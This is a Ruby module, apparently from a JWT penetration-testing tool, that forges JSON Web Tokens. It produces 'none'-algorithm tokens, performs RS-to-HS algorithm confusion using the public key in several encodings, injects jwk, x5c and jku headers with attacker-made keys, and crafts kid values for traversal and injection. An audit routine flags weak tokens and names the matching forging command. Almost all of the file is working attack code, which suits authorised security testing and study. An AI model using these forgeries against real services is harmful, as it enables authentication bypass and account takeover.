require "json"
require "openssl"
require_relative "token"
require_relative "signer"
require_relative "codec"
require_relative "crack"

module Forge
  module Attack
    module_function

    NONE_VARIANTS = %w[none None NONE nOnE].freeze

    def none_variants(token)
      out = []
      NONE_VARIANTS.each do |alg|
        header = token.header.merge("alg" => alg)
        dotted = unsigned(header, token.payload)
        out << { "alg" => alg, "variant" => "stripped", "token" => dotted }
        out << { "alg" => alg, "variant" => "no-dot", "token" => dotted.chomp(".") }
      end
      out
    end

    def null_signature(token)
      unsigned(token.header, token.payload)
    end

    def unsigned(header, payload)
      "#{Codec.encode_json(header)}.#{Codec.encode_json(payload)}."
    end

    def confusion(token, public_pem)
      confusion_variants(token, public_pem).first&.fetch("token")
    end

    def confusion_variants(token, public_pem, algorithm = "HS256")
      algorithm = algorithm.to_s.upcase
      algorithm = "HS256" unless Signer.hmac?(algorithm)
      header = token.header.merge("alg" => algorithm)
      input = "#{Codec.encode_json(header)}.#{Codec.encode_json(token.payload)}"
      key_forms(public_pem).map do |name, secret|
        { "form" => name, "token" => "#{input}.#{Codec.encode(Signer.hmac(algorithm, secret, input))}" }
      end
    end

    def key_forms(public_pem)
      forms = { "raw" => public_pem }
      begin
        key = OpenSSL::PKey::RSA.new(public_pem)
        spki = key.public_key.to_pem
        forms["spki"] = spki
        forms["spki-no-newline"] = spki.chomp
        forms["spki-trailing-newline"] = spki.chomp + "\n"
        forms["spki-crlf"] = spki.gsub("\n", "\r\n")
        forms["der"] = key.public_key.to_der
      rescue OpenSSL::PKey::PKeyError
        nil
      end
      forms
    end

    def jwk_injection(token, payload)
      key = OpenSSL::PKey::RSA.new(2048)
      header = token.header.merge("alg" => "RS256", "jwk" => public_jwk(key, token.header["kid"] || "forge"))
      { "token" => rsa_token(key, header, payload), "private_key" => key.to_pem }
    end

    def x5c_injection(token, payload)
      key = OpenSSL::PKey::RSA.new(2048)
      certificate = self_signed(key)
      header = token.header.merge("alg" => "RS256", "x5c" => [standard64(certificate.to_der)])
      { "token" => rsa_token(key, header, payload), "private_key" => key.to_pem }
    end

    def self_signed(key)
      certificate = OpenSSL::X509::Certificate.new
      certificate.version = 2
      certificate.serial = OpenSSL::BN.new(OpenSSL::Random.random_bytes(8).unpack1("Q>"))
      name = OpenSSL::X509::Name.parse("/CN=forge")
      certificate.subject = name
      certificate.issuer = name
      certificate.public_key = key.public_key
      certificate.not_before = Time.now - 3600
      certificate.not_after = Time.now + 3600
      certificate.sign(key, OpenSSL::Digest.new("SHA256"))
      certificate
    end

    def standard64(bytes)
      [bytes].pack("m0")
    end

    def jku_injection(token, url, payload)
      key = OpenSSL::PKey::RSA.new(2048)
      kid = token.header["kid"] || "forge"
      header = token.header.merge("alg" => "RS256", "jku" => url, "kid" => kid)
      {
        "token" => rsa_token(key, header, payload),
        "jwks" => JSON.generate("keys" => [public_jwk(key, kid)]),
        "private_key" => key.to_pem,
      }
    end

    def kid_file(token, path, secret, payload)
      header = token.header.merge("alg" => "HS256", "kid" => path)
      hmac_token(header, payload, secret.to_s)
    end

    def kid_injection(token, injection, secret, payload)
      header = token.header.merge("alg" => "HS256", "kid" => injection)
      hmac_token(header, payload, secret.to_s)
    end

    def tamper(token, changes, secret: nil, algorithm: nil, none: false)
      payload = token.payload.is_a?(Hash) ? token.payload.merge(changes) : changes
      return unsigned(token.header.merge("alg" => "none"), payload) if none

      algorithm ||= Signer.hmac?(token.algorithm) ? token.algorithm : "HS256"
      sign(payload, secret, algorithm, header: token.header)
    end

    def sign(payload, secret, algorithm, header: nil)
      raise ArgumentError, "a secret is required to sign" if secret.nil?
      raise ArgumentError, "unsupported algorithm #{algorithm}" unless Signer.hmac?(algorithm)

      head = (header || {}).merge("alg" => algorithm.to_s.upcase, "typ" => "JWT")
      hmac_token(head, payload, secret)
    end

    def public_jwk(key, kid)
      {
        "kty" => "RSA",
        "kid" => kid,
        "use" => "sig",
        "n" => Codec.encode(key.n.to_s(2)),
        "e" => Codec.encode(key.e.to_s(2)),
      }
    end

    def rsa_token(key, header, payload)
      input = "#{Codec.encode_json(header)}.#{Codec.encode_json(payload)}"
      "#{input}.#{Codec.encode(key.sign(OpenSSL::Digest.new('SHA256'), input))}"
    end

    def hmac_token(header, payload, secret)
      input = "#{Codec.encode_json(header)}.#{Codec.encode_json(payload)}"
      "#{input}.#{Codec.encode(Signer.hmac(header['alg'], secret, input))}"
    end

    def audit(token)
      findings = []
      alg = token.algorithm
      if alg.empty?
        findings << severity("info", "the header declares no algorithm")
      elsif NONE_VARIANTS.map(&:downcase).include?(alg.downcase)
        findings << severity("critical", "algorithm is '#{alg}'; a server honouring it accepts unsigned tokens")
      elsif Signer.hmac?(alg)
        findings << symmetric_finding(token, alg)
      elsif Signer.rsa?(alg) || alg.upcase.start_with?("PS")
        findings << severity("info", "#{alg} is asymmetric; test algorithm confusion with the confusion command")
      end

      findings.concat(header_findings(token.header))
      findings.concat(payload_findings(token.payload))
      findings
    end

    def symmetric_finding(token, alg)
      found = Crack.run(token, Crack.common)
      return severity("critical", "#{alg} secret recovered from the built-in list: #{found.inspect}") if found

      severity("info", "#{alg} is symmetric; a weak secret can be recovered offline (try the crack command)")
    end

    def header_findings(header)
      findings = []
      findings << severity("critical", "header embeds a 'jwk'; forge the jwk command to exploit it") if header.key?("jwk")
      findings << severity("high", "header sets 'jku' (#{header["jku"]}); forge the jku command to exploit it") if header.key?("jku")
      findings << severity("high", "header sets 'x5u' (#{header["x5u"]}); certificate retrieval may be coerced to an attacker URL") if header.key?("x5u")
      findings << severity("medium", "header sets 'kid' (#{header["kid"]}); forge the kid command for traversal and injection") if header.key?("kid")
      findings
    end

    def payload_findings(payload)
      return [] unless payload.is_a?(Hash)

      findings = []
      if payload.key?("exp")
        findings << severity("medium", "'exp' is a string, which some verifiers mishandle as a type confusion") if payload["exp"].is_a?(String)
        findings << severity("info", "token expired at #{Time.at(payload["exp"].to_i).utc}") if payload["exp"].to_i < Time.now.to_i
      else
        findings << severity("medium", "payload has no 'exp'; the token never expires")
      end
      findings << severity("info", "payload has no 'aud' claim") unless payload.key?("aud")
      findings << severity("info", "payload has no 'iss' claim") unless payload.key?("iss")
      findings
    end

    def severity(level, message)
      { "severity" => level, "message" => message }
    end
  end
end
